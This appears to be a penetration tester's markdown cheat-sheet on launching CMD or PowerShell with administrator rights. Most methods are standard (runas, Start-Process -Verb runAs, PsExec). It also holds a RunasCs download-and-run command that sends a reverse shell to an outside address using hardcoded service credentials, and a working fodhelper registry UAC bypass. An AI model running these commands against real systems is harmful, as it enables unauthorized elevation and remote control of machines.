## ⚡️ Running CMD as Administrator (Privilege Elevation)

This note covers all methods to launch a Command Prompt or any process with **Administrator privileges** from a CMD or PowerShell context.

---
## Runas Cs
```powershell
iwr -uri http://10.10.16.222:80/Scripts/RunasCs.exe -Outfile runas.exe
```

```
.\runas.exe svc_mssql trustno1 cmd.exe -r 192.168.45.186:4444 
```
### 🧭 1. Run CMD as Admin Using PowerShell (Triggers UAC Prompt)

```powershell
powershell Start-Process cmd -Verb runAs
```

> 💡 Opens a new elevated CMD window. You must confirm the UAC prompt.

---

### 🔐 2. Use `runas` with Admin Credentials

```cmd
runas /user:Administrator cmd
```

```cmd
runas /user:.\LocalAdmin cmd
```

> 🔒 Prompts for the password of the specified admin account.  
> Use `.\` to specify a local account instead of a domain account.

---

### 🛠️ 3. Use PsExec to Launch CMD as SYSTEM

```cmd
PsExec.exe -i -s cmd.exe
```

> ✅ This gives you a SYSTEM-level shell (if PsExec is available and you're already admin).

Download PsExec from:
```
https://learn.microsoft.com/en-us/sysinternals/downloads/psexec
```

---

### 🧠 4. Run PowerShell as Admin (From CMD or PowerShell)

```powershell
Start-Process powershell -Verb runAs
```

> 🔄 Use this to elevate to a PowerShell session if needed.

---

### ⚠️ Important Notes

```text
- You CANNOT elevate from a standard user account without entering admin credentials.
- Windows enforces this using UAC (User Account Control).
- To elevate silently or bypass UAC, you'd need:
    - Admin credentials
    - Exploit or vulnerability
    - Token impersonation (via Mimikatz or similar)
```

---

### 🧪 Want to Elevate via UAC Bypass (If Already Admin)?

```powershell
reg add HKCU\Software\Classes\ms-settings\shell\open\command /d "cmd.exe" /f
reg add HKCU\Software\Classes\ms-settings\shell\open\command /v "DelegateExecute" /f
start fodhelper.exe
```

> ⚠️ Works only if you're **already local admin**, but not elevated.
> This triggers `fodhelper.exe`, a trusted binary, to run `cmd.exe` as admin with no UAC prompt.

---

### ✅ Summary Table

| Method                          | Privilege Level    | Requires Admin? | UAC Prompt |
|---------------------------------|--------------------|------------------|------------|
| `Start-Process cmd -Verb runAs` | Administrator      | Yes              | Yes        |
| `runas /user:Administrator`     | Administrator      | Yes (password)   | No         |
| `PsExec -i -s`                  | SYSTEM             | Yes              | No         |
| UAC Bypass via `fodhelper`      | Administrator      | Already admin    | No         |

---

> 🧠 Pro Tip: Always check `whoami` after elevation to confirm your context.
